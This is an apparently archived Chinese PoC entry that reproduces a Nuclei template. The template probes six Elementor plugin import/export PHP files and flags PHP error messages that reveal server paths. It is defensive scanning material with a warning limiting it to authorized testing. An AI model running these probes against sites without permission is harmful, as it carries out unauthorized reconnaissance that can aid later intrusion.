---
title: 'wordpress-elementor-fpd: WordPress Elementor Page Builder - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Elementor Page Builder
published: '2026-01-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-elementor-fpd.yaml
biupoc_url: https://poc.biu.life/ti/o-SyyQBAJS2t4bYAteJ-2FigXPjcKPyKOAGRtThZfZ1T3Z9EnO3mA_2pR27LLyEAKKQQ95nCAjqS7zeJbx8pc159K38J8CPxsLFJPQD9IfHis6Zn60D1x9fC7Bie
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-elementor-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20807067417
- https://cve.imfht.com/poc_detail/e314011e5320358e2923a2892c9d978c96b4a3f7
- https://github.com/projectdiscovery/nuclei-templates/tree/main/http/misconfiguration/wordpress
---

# wordpress-elementor-fpd: WordPress Elementor Page Builder - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/o-SyyQBAJS2t4bYAteJ-2FigXPjcKPyKOAGRtThZfZ1T3Z9EnO3mA_2pR27LLyEAKKQQ95nCAjqS7zeJbx8pc159K38J8CPxsLFJPQD9IfHis6Zn60D1x9fC7Bie) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Elementor Page Builder
- **收录日期**：2026-01-09
- **PoC 状态**：Public

## 描述

WordPress Plugin Elementor Page Builder plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wordpress-elementor-fpd

info:
  name: WordPress Elementor Page Builder - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Elementor Page Builder plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/elementor/
  metadata:
    plugin: elementor
    verified: true
    max-request: 6
  tags: wp,wordpress,wp-plugin,fpd,elementor,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/elementor/app/modules/import-export/runners/export/wp-content.php"
      - "{{BaseURL}}/wp-content/plugins/elementor/app/modules/import-export/runners/import/wp-content.php"
      - "{{BaseURL}}/wp-content/plugins/elementor/app/modules/import-export/runners/revert/wp-content.php"
      - "{{BaseURL}}/wp-content/plugins/elementor/app/modules/import-export-customization/runners/export/wp-content.php"
      - "{{BaseURL}}/wp-content/plugins/elementor/app/modules/import-export-customization/runners/import/wp-content.php"
      - "{{BaseURL}}/wp-content/plugins/elementor/app/modules/import-export-customization/runners/revert/wp-content.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "elementor")'
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4b0a00483046022100f8a5739fadd8e323623f76743f92515d4330c005ed582e414661888e546b1b22022100b79f935a5b347ead54d33929782b5c480a3736585ef75a932c2cc15ee684cf52:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-elementor-fpd-wordpress-elementor-page-builder-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-elementor-fpd-wordpress-elementor-page-builder-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-elementor-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20807067417
- https://cve.imfht.com/poc_detail/e314011e5320358e2923a2892c9d978c96b4a3f7
- https://github.com/projectdiscovery/nuclei-templates/tree/main/http/misconfiguration/wordpress
